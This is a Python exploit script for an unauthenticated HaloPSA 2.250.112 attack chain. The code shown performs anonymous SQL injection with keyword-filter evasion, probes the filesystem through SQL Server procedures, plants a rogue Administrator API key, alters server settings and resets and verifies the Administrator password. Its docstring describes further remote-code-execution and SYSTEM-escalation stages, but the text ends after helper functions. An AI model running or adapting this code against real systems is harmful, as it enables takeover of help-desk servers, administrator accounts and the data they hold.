#!/usr/bin/env python3
"""HaloPSA 2.250.112 unauthenticated RCE -> SYSTEM chain.

The chain is strictly limited to the exact build and layout it was validated on:
  1. anonymous Slack-import trust bypass -> caller SQL at the asset-field sink
  2. SQL-created, time-bounded Administrator API application
  3. EmailStore staging under the IIS web root
  4. workflow preview -> CoreHtmlToImage -> wkhtmltoimage 0.12.5 RCE
  5. app-pool SeImpersonatePrivilege -> McpManagementService objref-in-Stat -> SYSTEM
  6. optional Administrator password reset with printed login credentials and login verification

Running this file performs one attributable live run by default. Use --check for a
read-only build/connectivity preflight or --dry-run for a zero-request plan. The
temporary API key is printed to stdout and retained for its configured TTL by default;
it is never written to the evidence JSON. Use --no-retain-admin-key and
--no-print-admin-key for a self-cleaning proof run.
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import ipaddress
import json
import os
import re
import secrets
import socket
import subprocess
import sys
import time
import uuid
from datetime import datetime, timezone
from html.parser import HTMLParser
from pathlib import Path
from urllib.parse import quote, urljoin, urlsplit, urlunsplit

try:
    import requests
except ImportError:  # handled in main() so --help still works on a bare system
    requests = None

CHAIN_VERSION = "1.0"
DEFAULT_TARGET = "https://10.30.1.202"
DEFAULT_WEB_ROOT = r"C:\Halo\WebApp\api"
DEFAULT_STATIC_PREFIX = "/api/Attachments/SentItems/"
DEFAULT_ADMIN_AGENT_ID = 3
EXPECTED_APP_VERSION = "2.250.112"
EXPECTED_DATABASE_VERSION = "2250"

HERE = Path(__file__).resolve().parent
ROOT = HERE if (HERE / "bin").is_dir() else HERE.parents[2]
DEFAULT_HELPER = HERE / "bin/ObjrefSystemHelper.exe"
DEFAULT_HELPER_SOURCE = HERE / "src/ObjrefSystemHelper.cs"
REVERSE_LISTENER = HERE / "reverse_listener.py"
INTERACTIVE_LISTENER = HERE / "interactive_listener.py"

EXIT_OK = 0
EXIT_USAGE = 2
EXIT_TARGET = 3
EXIT_EXPLOIT = 4
EXIT_CLEANUP = 5


class ConfigError(RuntimeError):
    pass


class TargetCheckError(RuntimeError):
    pass


class ExploitError(RuntimeError):
    pass


def now_utc() -> str:
    return datetime.now(timezone.utc).isoformat()


def sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def log(args: argparse.Namespace, message: str) -> None:
    if getattr(args, "verbose", False):
        print(f"[chain-06] {message}", file=sys.stderr, flush=True)


def parse_target(raw: str) -> tuple[str, str, int]:
    raw = raw.strip()
    if not raw or any(ch.isspace() for ch in raw):
        raise ConfigError("--target must be an HTTPS origin without whitespace")
    parsed = urlsplit(raw)
    if parsed.scheme.lower() != "https":
        raise ConfigError("--target must use https://; plaintext HTTP is not supported")
    if not parsed.hostname:
        raise ConfigError("--target is missing a hostname")
    if parsed.username is not None or parsed.password is not None:
        raise ConfigError("--target must not contain credentials")
    if parsed.path not in ("", "/") or parsed.query or parsed.fragment:
        raise ConfigError("--target must be an origin only, for example https://host or https://host:8443")
    try:
        port = parsed.port or 443
    except ValueError as exc:
        raise ConfigError(f"invalid target port: {exc}") from exc
    if not 1 <= port <= 65535:
        raise ConfigError("target port is out of range")
    host_for_netloc = f"[{parsed.hostname}]" if ":" in parsed.hostname and not parsed.netloc.startswith("[") else parsed.hostname
    if parsed.port:
        host_for_netloc = f"{host_for_netloc}:{parsed.port}"
    origin = urlunsplit(("https", host_for_netloc, "", "", "")).rstrip("/")
    return origin, parsed.hostname, port


def validate_web_root(value: str) -> str:
    value = value.replace("/", "\\").rstrip("\\")
    if not re.fullmatch(r"[A-Za-z]:\\[A-Za-z0-9 _.\\-]+", value):
        raise ConfigError("--web-root must be a simple absolute Windows drive path (letters, digits, space, dot, dash, underscore)")
    if any(part == ".." for part in value.split("\\")):
        raise ConfigError("--web-root must not contain '..'")
    if value.lower().endswith(r"\attachments"):
        raise ConfigError("--web-root must be the API web root, not the Attachments directory")
    return value


def validate_static_prefix(value: str) -> str:
    value = value.strip()
    if not value.startswith("/") or not value.endswith("/"):
        raise ConfigError("--static-prefix must start and end with '/'")
    if not re.fullmatch(r"/[A-Za-z0-9_.~/-]+", value) or ".." in value or "//" in value:
        raise ConfigError("--static-prefix contains unsupported characters or traversal")
    return value


def detect_callback_host(target_host: str) -> str:
    """Select the local source address the kernel would use to reach the target (no packet sent)."""
    try:
        infos = socket.getaddrinfo(target_host, 443, type=socket.SOCK_DGRAM)
    except OSError as exc:
        raise ConfigError(f"could not resolve target host for callback routing: {exc}") from exc
    errors = []
    for family, socktype, proto, _canon, sockaddr in infos:
        try:
            sock = socket.socket(family, socktype, proto)
            try:
                sock.connect(sockaddr)
                local = sock.getsockname()[0]
            finally:
                sock.close()
            ip = ipaddress.ip_address(local)
            if not ip.is_unspecified:
                return local
        except OSError as exc:
            errors.append(str(exc))
    raise ConfigError("could not infer a local callback address; pass --callback-host explicitly" + (f": {errors[-1]}" if errors else ""))


def validate_callback_host(host: str, target_host: str) -> str:
    if host == "auto":
        host = detect_callback_host(target_host)
    try:
        ip = ipaddress.ip_address(host)
    except ValueError as exc:
        raise ConfigError("--callback-host must be an IP address literal or 'auto'") from exc
    if ip.is_unspecified or ip.is_multicast:
        raise ConfigError("--callback-host must be a specific unicast address, not wildcard or multicast")
    target_ip = None
    try:
        target_ip = ipaddress.ip_address(target_host)
    except ValueError:
        pass
    if ip.is_loopback and target_ip is not None and not target_ip.is_loopback:
        raise ConfigError("refusing a loopback callback address for a non-loopback target")
    return host


def assert_callback_bindable(host: str, port: int) -> None:
    family = socket.AF_INET6 if ":" in host else socket.AF_INET
    sock = socket.socket(family, socket.SOCK_STREAM)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((host, port))
    except OSError as exc:
        raise ConfigError(f"cannot bind callback listener on {host}:{port}: {exc}") from exc
    finally:
        sock.close()


class HaloClient:
    def __init__(self, origin: str, timeout: int) -> None:
        if requests is None:
            raise ConfigError("Python package 'requests' is not installed")
        self.origin = origin
        self.timeout = timeout
        self.session = requests.Session()
        self.session.trust_env = False
        try:
            import urllib3
            urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        except Exception:
            pass
        self.session.verify = False  # standalone /tmp/Halo2Shell copy: TLS verification disabled per operator request
        self.session.max_redirects = 0
        self.session.headers["User-Agent"] = f"Halo2Shell/{CHAIN_VERSION}"

    def request(self, method: str, path: str, api_key: str | None = None, **kwargs):
        if not path.startswith("/"):
            raise ValueError("HaloClient only accepts origin-relative paths")
        headers = dict(kwargs.pop("headers", {}))
        if api_key:
            headers["X-Halo-Api-Key"] = api_key
        kwargs.setdefault("timeout", self.timeout)
        kwargs.setdefault("allow_redirects", False)
        return self.session.request(method, self.origin + path, headers=headers, **kwargs)

    def api(self, method: str, path: str, api_key: str | None = None, **kwargs):
        return self.request(method, path, api_key=api_key, **kwargs)


# ---------------------------------------------------------------------------
# SQL injection and admin-API primitives
# ---------------------------------------------------------------------------

def _sql_escape(value: str) -> str:
    return value.replace("'", "''")


def dynamic_exec(sql_command: str) -> str:
    """Run T-SQL through EXEC while splitting filter-blocked whole keywords."""
    banned = ("UPDATE", "DELETE", "INSERT", "INTO", "ALTER", "DROP", "GRANT", "REVOKE", "DENY")
    pieces: list[str] = []
    current: list[str] = []

    def flush() -> None:
        if current:
            pieces.append("N'" + _sql_escape("".join(current)) + "'")
            current.clear()

    i = 0
    while i < len(sql_command):
        hit = None
        for word in banned:
            if sql_command.startswith(word, i):
                before_ok = i == 0 or (not sql_command[i - 1].isalnum() and sql_command[i - 1] != "_")
                end = i + len(word)
                after_ok = end == len(sql_command) or (not sql_command[end].isalnum() and sql_command[end] != "_")
                if before_ok and after_ok:
                    hit = (word, end)
                    break
        if hit is None:
            current.append(sql_command[i])
            i += 1
            continue
        word, end = hit
        flush()
        mid = len(word) // 2
        pieces.append("N'" + word[:mid] + "'")
        pieces.append("N'" + word[mid:] + "'")
        i = end
    flush()
    expr = " + ".join(pieces) if pieces else "N''"
    return (
        "DECLARE @q nvarchar(max)=" + expr + ";\n"
        "BEGIN TRY EXEC(@q); END TRY BEGIN CATCH "
        "SELECT N'1' AS id, N'ERR:'+ERROR_MESSAGE() AS display; END CATCH;"
    )


def fieldinfo_sql(client: HaloClient, api_key: str, sql: str, label: str = "sql") -> dict:
    obj = {
        "id": 256,
        "name": "HALOPSA_OP_SQL",
        "type": 2,
        "sqllookup": sql,
        "sql_connection_type": 1,
        "load_type": 0,
        "extratype": 2,
        "_testsql": True,
    }
    response = client.api("POST", "/api/FieldInfo?bulkresponse=true", api_key=api_key, json=[obj])
    out = {"label": label, "http_status": response.status_code, "bytes": len(response.content)}
    try:
        body = response.json()
    except Exception:
        out["error"] = response.text[:300]
        return out
    item = body[0] if isinstance(body, list) and body else body
    if isinstance(item, dict) and "status_code" in item:
        out["item_status"] = item.get("status_code")
        payload = item.get("response", item)
    else:
        payload = item
    if isinstance(payload, dict) and isinstance(payload.get("values"), list):
        rows = []
        for value in payload["values"][:200]:
            if isinstance(value, dict):
                rows.append({"id": value.get("id"), "display": value.get("name", value.get("display"))})
        out["rows"] = rows
    elif isinstance(payload, str):
        out["response_excerpt"] = payload[:300]
    return out


def sql_rows(client: HaloClient, api_key: str, sql: str, label: str) -> list[dict]:
    result = fieldinfo_sql(client, api_key, sql, label)
    if result.get("http_status") not in (200, 207):
        raise ExploitError(f"{label}: FieldInfo HTTP {result.get('http_status')}")
    return result.get("rows") or []


def sql_scalar(client: HaloClient, api_key: str, sql: str, label: str) -> str:
    rows = sql_rows(client, api_key, sql, label)
    if not rows:
        raise ExploitError(f"{label}: SQL returned no rows")
    return str(rows[0].get("display") or "")


def fileexist_sql(path: str) -> str:
    query = (
        "SET NOCOUNT ON; CREATE TABLE #f (a int,b int,c int); "
        "INSERT #f EXEC master.sys.xp_fileexist N'" + _sql_escape(path) + "'; "
        "SELECT TOP 1 N'1' AS id, CAST(CONCAT(N'exists=',a,N'|isdir=',b,N'|parent=',c) AS nvarchar(200)) AS display FROM #f;"
    )
    return dynamic_exec(query)


def sql_fileexist(client: HaloClient, api_key: str, path: str) -> str:
    return sql_scalar(client, api_key, fileexist_sql(path), "fileexist")


def path_absent(state: str | None) -> bool:
    return isinstance(state, str) and "exists=0" in state and "isdir=0" in state


def directory_exists(client: HaloClient, api_key: str, path: str) -> bool:
    state = sql_fileexist(client, api_key, path)
    return isinstance(state, str) and ("isdir=1" in state or "exists=1" in state)


def ticket_validation_payload(summary: str, **kwargs) -> dict:
    payload = {
        "summary": summary,
        "details": "controlled operator-chain fixture",
        "impact": 1,
        "urgency": 1,
        "_validate_only": True,
        "_isimport": True,
        "_importtype": "slack",
    }
    payload.update(kwargs)
    return payload


def cleanup_driver(client: HaloClient, targets: list[int]) -> dict:
    nonce = secrets.token_hex(4)
    first = client.api("POST", "/api/Tickets", json=[ticket_validation_payload("HALOPSA-OP-LOOKAHEAD-" + nonce)])
    if first.status_code != 201:
        return {"lookahead_status": first.status_code}
    try:
        driver_id = int(first.json()["id"])
    except Exception:
        return {"lookahead_status": 201, "parse_error": True}
    actions = []
    for ticket_id in targets + [driver_id]:
        actions.append({
            "outcome": "Controlled cleanup",
            "note_html": "remove disposable operator-chain fixture",
            "new_ticket": {
                "id": ticket_id,
                "deleted": True,
                "_novalidate": True,
                "summary": "cleanup",
                "details": "cleanup",
            },
        })
    outer = {
        "summary": "HALOPSA-OP-DRIVER-" + nonce,
        "details": "one-shot cleanup",
        "impact": 1,
        "urgency": 1,
        "_isimport": True,
        "_importtype": "slack",
        "_dont_fire_automations": True,
        "_prevent_outgoing": True,
        "sendack": False,
        "extra_actions": actions,
    }
    response = client.api("POST", "/api/Tickets?includeallwarnings=true", json=[outer])
    return {"driver": driver_id, "status": response.status_code}


def asset_action_sql(client: HaloClient, sql: str) -> dict:
    """Run SQL through the unauthenticated Slack-import asset-field sink."""
    nonce = secrets.token_hex(5)
    inventory = f"HALOPSA-OP-{nonce}"[:80]
    first = client.api("POST", "/api/Tickets", json=[ticket_validation_payload("HALOPSA-OP-LOOKAHEAD-" + nonce)])
    if first.status_code != 201:
        raise ExploitError(f"anonymous SQL entry returned HTTP {first.status_code}, expected 201")
    try:
        lookahead_ticket = int(first.json()["id"])
    except Exception as exc:
        raise ExploitError("anonymous SQL entry did not return a ticket id") from exc

    sql_body = (
        "SET NOCOUNT ON;\n"
        f"DECLARE @d nvarchar(max)=N'MERGE Device AS t USING (SELECT did FROM Device WHERE dinvno=N'''+N'{inventory}'+N''') AS s ON t.did=s.did WHEN MATCHED THEN DEL'+N'ETE;';\n"
        "EXEC(@d);\n"
        f"IF EXISTS (SELECT 1 FROM Device WHERE dinvno=N'{inventory}') THROW 51000, N'HALOPSA cleanup incomplete', 1;\n"
        + sql + "\n"
        "SELECT 1 AS id, N'1' AS display;"
    )
    asset = {
        "assettype_id": 1,
        "site_id": 1,
        "inventory_number": inventory,
        "inactive": True,
        "_donotvalidate": True,
        "_ignore_mandatory": True,
        "do_not_apply_template_in_the_api": True,
        "fields": [{
            "id": 999999,
            "typeinfo_id": 999999,
            "name": "HALOPSA_OP_SQL",
            "validate": "V",
            "extratype": 2,
            "load_type": 0,
            "sql_connection_type": 1,
            "sqllookup": sql_body,
            "value": "1",
            "access_level": 0,
        }],
    }
    outer = {
        "summary": "HALOPSA-OP-" + nonce,
        "details": "controlled operator-chain SQL step",
        "impact": 1,
        "urgency": 1,
        "_isimport": True,
        "_importtype": "slack",
        "_dont_fire_automations": True,
        "_prevent_outgoing": True,
        "sendack": False,
        "extra_actions": [{
            "outcome": "Controlled operator SQL",
            "action_systemid": 128,
            "note_html": "controlled",
            "new_asset": asset,
        }, {
            "outcome": "Fixture cleanup",
            "note_html": "cleanup",
            "new_ticket": {
                "id": lookahead_ticket,
                "deleted": True,
                "_novalidate": True,
                "summary": "cleanup",
                "details": "cleanup",
            },
        }],
    }
    started = time.perf_counter()
    response = client.api("POST", "/api/Tickets?includeallwarnings=true", json=[outer])
    elapsed = round(time.perf_counter() - started, 3)

    deletion_check = client.api(
        "POST", "/api/Tickets",
        json=[ticket_validation_payload("HALOPSA-OP-DELETECHECK-" + nonce, id=lookahead_ticket)],
    )
    deleted = deletion_check.status_code == 400 and "Record not found" in deletion_check.text
    cleanup = {} if deleted else cleanup_driver(client, [lookahead_ticket])
    result = {
        "status": response.status_code,
        "elapsed_seconds": elapsed,
        "lookahead_ticket_deleted": deleted,
        "fallback_cleanup": cleanup,
    }
    if response.status_code != 201:
        result["response_excerpt"] = response.text[:1200]
    return result


def insert_api_app_sql(app_id: str, client_id: str, api_key_hash: str, agent_id: int,
                       ttl_minutes: int, marker: str) -> str:
    columns = (
        "Id, Discriminator, ClientId, ClientSecret, ConcurrencyToken, ConsentType, DisplayName, Permissions, "
        "PostLogoutRedirectUris, Properties, RedirectUris, Type, AgentID, Inactive, GrantType, AllowAgents, "
        "AllowUsers, OrganisationID, AreaID, SupplierId, UseCookieAuth, apiKey1, apiKey1DateGenerated, "
        "apiKey1LastUseDate, apiKey1ExpiryDate, apiKey2, apiKey2DateGenerated, apiKey2LastUseDate, apiKey2ExpiryDate, "
        "apiKeyExpiryDays, description, creation_date, createdby_agent_id"
    )
    values = (
        f"N''{app_id}'', N''NHD_Identity_Application'', N''{client_id}'', NULL, N''{uuid.uuid4()}'', NULL, "
        f"N''{marker}'', N''[]'', NULL, NULL, NULL, "
        f"N''hybrid'', {int(agent_id)}, 0, N''api_key'', 1, 0, NULL, NULL, NULL, 0, "
        f"N''$SHA256${api_key_hash}'', GETUTCDATE(), NULL, DATEADD(minute,{int(ttl_minutes)},GETUTCDATE()), "
        "NULL, NULL, NULL, NULL, 1, N''HALOPSA operator temporary API key'', GETUTCDATE(), -1"
    )
    return (
        "DECLARE @sql nvarchar(max)=N'INS'+N'ERT IN'+N'TO NHD_IDENTITY_APPLICATION (" + columns + ") VALUES (" + values + ");'"
        "+N' INS'+N'ERT IN'+N'TO NHD_Identity_ApplicationScope (ApplicationId, Description) VALUES (N''" + app_id + "'', N''all'');';\n"
        "EXEC(@sql);\n"
        f"IF NOT EXISTS (SELECT 1 FROM NHD_IDENTITY_APPLICATION WHERE Id=N'{app_id}' AND ClientId=N'{client_id}' AND GrantType=N'api_key') THROW 51020, N'HALOPSA app setup failed', 1;\n"
        f"IF NOT EXISTS (SELECT 1 FROM NHD_Identity_ApplicationScope WHERE ApplicationId=N'{app_id}' AND Description=N'all') THROW 51021, N'HALOPSA scope setup failed', 1;"
    )


def delete_api_app_sql(app_id: str) -> str:
    return (
        f"IF NOT EXISTS (SELECT 1 FROM NHD_IDENTITY_APPLICATION WHERE Id=N'{app_id}' AND GrantType=N'api_key' AND DisplayName LIKE N'HALOPSA-OP-%') "
        "THROW 51024, N'HALOPSA refusal: app is not a marked operator-chain key', 1;\n"
        "DECLARE @del nvarchar(max)=N'DEL'+N'ETE FROM NHD_Identity_ApplicationScope WHERE ApplicationId=N''" + app_id + "''; '"
        "+N'DEL'+N'ETE FROM NHD_IDENTITY_APPLICATION WHERE Id=N''" + app_id + "'';';\n"
        "EXEC(@del);\n"
        f"IF EXISTS (SELECT 1 FROM NHD_IDENTITY_APPLICATION WHERE Id=N'{app_id}') THROW 51022, N'HALOPSA app removal failed', 1;\n"
        f"IF EXISTS (SELECT 1 FROM NHD_Identity_ApplicationScope WHERE ApplicationId=N'{app_id}') THROW 51023, N'HALOPSA scope removal failed', 1;\n"
        "SELECT N'1' AS id, N'deleted' AS display;"
    )


def choose_anchor(client: HaloClient, api_key: str, web_root: str) -> tuple[int, dict]:
    sentitems = web_root + r"\Attachments\SentItems"
    query = (
        "SET NOCOUNT ON;\n"
        "DECLARE @m int = COALESCE((SELECT MAX(esid) FROM EmailStore), 0);\n"
        "DECLARE @a int = COALESCE((SELECT MAX(atuniqueid) FROM Attachment WHERE attype=13), 0);\n"
        "IF OBJECT_ID(N'tempdb..#halo_dirs') IS NOT NULL DROP TABLE #halo_dirs;\n"
        "CREATE TABLE #halo_dirs(subdirectory nvarchar(1024), depth int, isfile int);\n"
        f"INSERT INTO #halo_dirs EXEC master.sys.xp_dirtree N'{_sql_escape(sentitems)}', 1, 1;\n"
        "DECLARE @d int = COALESCE((SELECT MAX(TRY_CONVERT(int, subdirectory)) FROM #halo_dirs WHERE isfile=0), 0);\n"
        "SELECT N'1' AS id, CAST(CONCAT(@m, N'|', @a, N'|', @d) AS nvarchar(100)) AS display;"
    )
    raw = sql_scalar(client, api_key, dynamic_exec(query), "anchor_inventory")
    try:
        max_email, max_attach, max_dir = [int(part) for part in raw.split("|")]
    except Exception as exc:
        raise ExploitError(f"could not parse EmailStore anchor maxima: {raw[:200]}") from exc
    candidate = max(max_email, max_attach, max_dir, 60000) + 1024
    for _ in range(32):
        blocked = [candidate + offset for offset in (0, 1, 2)
                   if directory_exists(client, api_key, web_root + rf"\Attachments\SentItems\{candidate + offset}")]
        if not blocked:
            return candidate, {
                "max_emailstore_esid": max_email,
                "max_attachment_atuniqueid": max_attach,
                "max_sentitems_directory": max_dir,
                "selected_anchor": candidate,
            }
        candidate += 1024
    raise ExploitError("could not find three consecutive unused SentItems directories")


# ---------------------------------------------------------------------------
# Halo fixture helpers
# ---------------------------------------------------------------------------

def parse_kv(text: str) -> dict[str, str]:
    out = {}
    for part in (text or "").split("|"):
        if "=" in part:
            key, value = part.split("=", 1)
            out[key] = value
    return out


def obj_id(parsed) -> int | None:
    value = parsed[0] if isinstance(parsed, list) and parsed and isinstance(parsed[0], dict) else parsed
    if not isinstance(value, dict):
        return None
    for key in ("id", "esid", "fhid", "faultid"):
        candidate = value.get(key)
        if isinstance(candidate, int) and candidate:
            return candidate
    return None


def json_body(response):
    try:
        return response.json()
    except Exception:
        return None


def create_emailstore(client: HaloClient, api_key: str, nonce: str, kind: str,
                      attachments: list[dict]) -> tuple[int, dict]:
    body = [{
        "emailsubject": f"RAVEN-WKHTML-{kind}-{nonce}",
        "emailbody_html": "Controlled reversible wkhtml proof fixture",
        "emailto": f"raven-{nonce}@halopsa-lab.invalid",
        "attachments": attachments,
    }]
    response = client.api("POST", "/api/EmailStore", api_key=api_key, json=body)
    parsed = json_body(response)
    first = parsed[0] if isinstance(parsed, list) and parsed and isinstance(parsed[0], dict) else parsed
    esid = None
    if isinstance(first, dict):
        esid = first.get("id") if isinstance(first.get("id"), int) else first.get("esid")
    meta = {"status": response.status_code, "bytes": len(response.content), "id": esid}
    return esid, meta


def data_uri(data: bytes) -> str:
    return "data:application/octet-stream;base64," + base64.b64encode(data).decode()


def control_baseline(client: HaloClient, api_key: str) -> dict:
    row1 = sql_scalar(client, api_key, (
        "SELECT TOP 1 N'1' AS id, CAST(CONCAT("
        "N'sched=',ISNULL(CAST(ruseschedulingservice AS nvarchar(10)),N'null'),"
        "N'|outgoing=',ISNULL(CAST(ruseoutgoingservice AS nvarchar(10)),N'null'),"
        "N'|reportdir=',COALESCE(rreportdir,N'<null>')) AS nvarchar(2000)) AS display FROM CONTROL;"
    ), "baseline_control")
    row3 = sql_scalar(client, api_key, (
        "SELECT TOP 1 N'1' AS id, CAST(CONCAT("
        "N'senddb=',ISNULL(CAST(rsendattachmentsfromdb AS nvarchar(10)),N'null'),"
        "N'|webmail=',ISNULL(CAST(rsendemailsviawebapp AS nvarchar(10)),N'null')) AS nvarchar(1000)) AS display FROM CONTROL3;"
    ), "baseline_control3")
    c1, c3 = parse_kv(row1), parse_kv(row3)
    return {
        "sched": int(c1.get("sched", "1")),
        "outgoing": bool(int(c1.get("outgoing", "1"))),
        "reportdir": c1.get("reportdir", r"C:\NetHelpDesk\Win\reports"),
        "senddb": bool(int(c3.get("senddb", "0"))),
        "webmail": bool(int(c3.get("webmail", "0"))),
        "raw": {"control": row1, "control3": row3},
    }


def set_control_values(client: HaloClient, api_key: str, values: dict) -> dict:
    escaped = _sql_escape(values["reportdir"])
    sql = (
        "UPDATE CONTROL SET rreportdir=N'" + escaped + "' WHERE rseq=1; "
        "SELECT N'1' AS id, CAST(CONCAT(N'reportdir=',rreportdir) AS nvarchar(500)) AS display FROM CONTROL;"
    )
    report = fieldinfo_sql(client, api_key, dynamic_exec(sql), "set_rreportdir")
    response = client.api("POST", "/api/Control", api_key=api_key, json=[{
        "useschedulingservice": values["sched"],
        "useoutgoingservice": values["outgoing"],
        "sendattachmentsfromdb": values["senddb"],
        "sendemailsviawebapp": values["webmail"],
    }])
    return {"reportdir": report, "flags_status": response.status_code}



class LoginFormParser(HTMLParser):
    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.forms: list[dict] = []
        self._form: dict | None = None

    def handle_starttag(self, tag: str, attrs) -> None:
        tag = tag.lower()
        attributes = dict(attrs)
        if tag == "form":
            self._form = {
                "action": attributes.get("action") or "",
                "method": (attributes.get("method") or "get").lower(),
                "hidden": {},
                "has_username": False,
            }
        elif tag == "input" and self._form is not None:
            name = attributes.get("name")
            if not name:
                return
            if name.lower() == "username":
                self._form["has_username"] = True
            if (attributes.get("type") or "").lower() == "hidden":
                self._form["hidden"][name] = attributes.get("value") or ""

    def handle_endtag(self, tag: str) -> None:
        if tag.lower() == "form" and self._form is not None:
            self.forms.append(self._form)
            self._form = None


def same_origin_url(url: str, origin: str) -> bool:
    try:
        left, right = urlsplit(url), urlsplit(origin)
        left_port = left.port or (443 if left.scheme == "https" else 80)
        right_port = right.port or (443 if right.scheme == "https" else 80)
    except ValueError:
        return False
    return (
        left.scheme.lower() == right.scheme.lower()
        and (left.hostname or "").lower() == (right.hostname or "").lower()
        and left_port == right_port
    )


def generate_admin_password(length: int = 24) -> str:
    """Generate a password satisfying HaloPSA strong-password checks without shell-hostile quoting."""
    lower = "abcdefghjkmnpqrstuvwxyz"
    upper = "ABCDEFGHJKLMNPQRSTUVWXYZ"
    digits = "23456789"
    special = "._-+=@#%"
    alphabet = lower + upper + digits + special
    length = max(24, min(int(length), 128))
    for _ in range(128):
        chars = [secrets.choice(lower), secrets.choice(upper), secrets.choice(digits), secrets.choice(special)]
        chars.extend(secrets.choice(alphabet) for _ in range(length - len(chars)))
        secrets.SystemRandom().shuffle(chars)
        candidate = "".join(chars)
        if not any(candidate[i] == candidate[i + 1] == candidate[i + 2] for i in range(len(candidate) - 2)):
            return candidate
    raise ExploitError("could not generate a password that satisfies the target policy")


def read_admin_password_policy(client: HaloClient, api_key: str) -> dict:
    control2 = parse_kv(sql_scalar(client, api_key, (
        "SELECT TOP 1 N'1' AS id, CAST(CONCAT("
        "N'allow_override=',ISNULL(CAST(rallowpasswordoverride AS nvarchar(10)),N'0'),"
        "N'|strength_level=',ISNULL(CAST(rpasswordstrengthlevel AS nvarchar(10)),N'0')) AS nvarchar(500)) AS display FROM CONTROL2;"
    ), "password_policy_control2"))
    control4 = parse_kv(sql_scalar(client, api_key, (
        "SELECT TOP 1 N'1' AS id, CAST(CONCAT("
        "N'char_length=',ISNULL(CAST(rpasswordcharlength AS nvarchar(10)),N'0')) AS nvarchar(200)) AS display FROM CONTROL4;"
    ), "password_policy_control4"))
    return {
        "allow_override": control2.get("allow_override") == "1",
        "strength_level": int(control2.get("strength_level") or 0),
        "char_length": int(control4.get("char_length") or 0),
    }


def get_admin_identity(client: HaloClient, api_key: str, agent_id: int) -> dict:
    response = client.api("GET", f"/api/Agent/{int(agent_id)}", api_key=api_key)
    if response.status_code != 200:
        raise ExploitError(f"GET /api/Agent/{agent_id} returned HTTP {response.status_code}")
    parsed = json_body(response)
    agent = parsed[0] if isinstance(parsed, list) and parsed and isinstance(parsed[0], dict) else parsed
    if not isinstance(agent, dict):
        raise ExploitError(f"GET /api/Agent/{agent_id} did not return an agent object")
    username = str(agent.get("name") or "").strip()
    email = str(agent.get("email") or "").strip() or None
    if not username:
        raise ExploitError(f"Administrator agent {agent_id} has no login username")
    return {
        "agent_id": int(agent_id),
        "username": username,
        "email": email,
        "firstname": agent.get("firstname"),
        "surname": agent.get("surname"),
    }


def reset_admin_password_via_api(client: HaloClient, api_key: str, agent_id: int,
                                 password: str | None) -> tuple[dict, dict, int, str]:
    policy = read_admin_password_policy(client, api_key)
    if not policy["allow_override"]:
        raise ExploitError("target CONTROL2.rallowpasswordoverride is disabled; refusing to alter the policy")
    minimum_length = 24
    if policy["strength_level"] == 2:
        minimum_length = max(minimum_length, int(policy["char_length"] or 10))
    if password is None or len(password) < minimum_length:
        password = generate_admin_password(minimum_length)
    identity = get_admin_identity(client, api_key, agent_id)
    response = client.api("POST", "/api/Agent", api_key=api_key, json=[{
        "id": int(agent_id),
        "password": password,
    }])
    if response.status_code not in (200, 201):
        raise ExploitError(f"Administrator password reset returned HTTP {response.status_code}")
    return identity, policy, response.status_code, password


def verify_admin_login(origin: str, username: str, password: str, timeout: int) -> dict:
    """Verify the reset through HaloPSA's own login form without following redirects."""
    if requests is None:
        raise ExploitError("Python package 'requests' is not installed")
    session = requests.Session()
    session.trust_env = False
    session.verify = False
    session.headers["User-Agent"] = f"Halo2Shell/{CHAIN_VERSION}"
    login_path = "/auth/account/login"
    page = session.get(origin + login_path, allow_redirects=False, timeout=timeout)
    if page.status_code != 200:
        raise ExploitError(f"GET {login_path} returned HTTP {page.status_code}")
    parser = LoginFormParser()
    parser.feed(page.text)
    form = next((item for item in parser.forms if item.get("has_username")), None)
    if form is None or form.get("method") != "post":
        raise ExploitError("could not identify the HaloPSA login form")
    action = urljoin(origin + login_path, form.get("action") or "/auth/Account/Login")
    if not same_origin_url(action, origin):
        raise ExploitError("login form action is outside the authorized target origin")
    data = dict(form.get("hidden") or {})
    data.update({"Username": username, "Password": password, "RememberMe": "false"})
    response = session.post(action, data=data, allow_redirects=False, timeout=timeout)
    location = response.headers.get("Location", "")
    try:
        location_path = urlsplit(location).path if location else None
    except ValueError:
        location_path = None
    identity_cookie = any("Identity" in cookie.name for cookie in session.cookies)
    same_origin_location = bool(location) and (
        location.startswith("/") or same_origin_url(urljoin(action, location), origin)
    )
    return {
        "status": response.status_code,
        "location_path": location_path,
        "identity_cookie": identity_cookie,
        "passed": response.status_code in (301, 302, 303, 307, 308) and identity_cookie and same_origin_location,
    }


def verify_build(client: HaloClient, args: argparse.Namespace) -> tuple[dict, bool]:
    response = client.request("GET", "/api/InstanceInfo?include_mobile_info=true", timeout=20)
    if response.status_code != 200:
        raise TargetCheckError(f"GET /api/InstanceInfo returned HTTP {response.status_code}")
    try:
        body = response.json()
    except Exception as exc:
        raise TargetCheckError("GET /api/InstanceInfo did not return JSON") from exc
    observed = {
        "app_name": body.get("app_name"),
        "app_version": str(body.get("app_version") or ""),
        "database_version": str(body.get("database_version") or ""),
    }
    expected = {
        "app_version": args.expected_app_version,
        "database_version": args.expected_database_version,
    }
    matched = (
        observed["app_version"] == expected["app_version"]
        and observed["database_version"] == expected["database_version"]
    )
    if not matched and not args.allow_unverified_build:
        raise TargetCheckError(
            "target build mismatch: observed "
            f"{observed['app_version'] or '<missing>'}/{observed['database_version'] or '<missing>'}, "
            f"expected {expected['app_version']}/{expected['database_version']}; "
            "this payload is build-specific, pass --allow-unverified-build only for an explicitly authorized revalidation"
        )
    if not matched:
        print(
            f"WARNING: proceeding against unverified build {observed['app_version']}/{observed['database_version']}",
            file=sys.stderr,
        )
    return observed, matched


def write_key_file(path: Path, api_key: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
    flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL
    fd = os.open(str(path), flags, 0o600)
    try:
        os.write(fd, (api_key + "\n").encode())
    finally:
        os.close(fd)


def assert_no_secrets_in_evidence(ev: dict, secret_values: list[str | None]) -> None:
    blob = json.dumps(ev, sort_keys=True, default=str)
    if any(value and value in blob for value in secret_values):
        raise ExploitError("refusing to write evidence: secret material appeared in the evidence object")


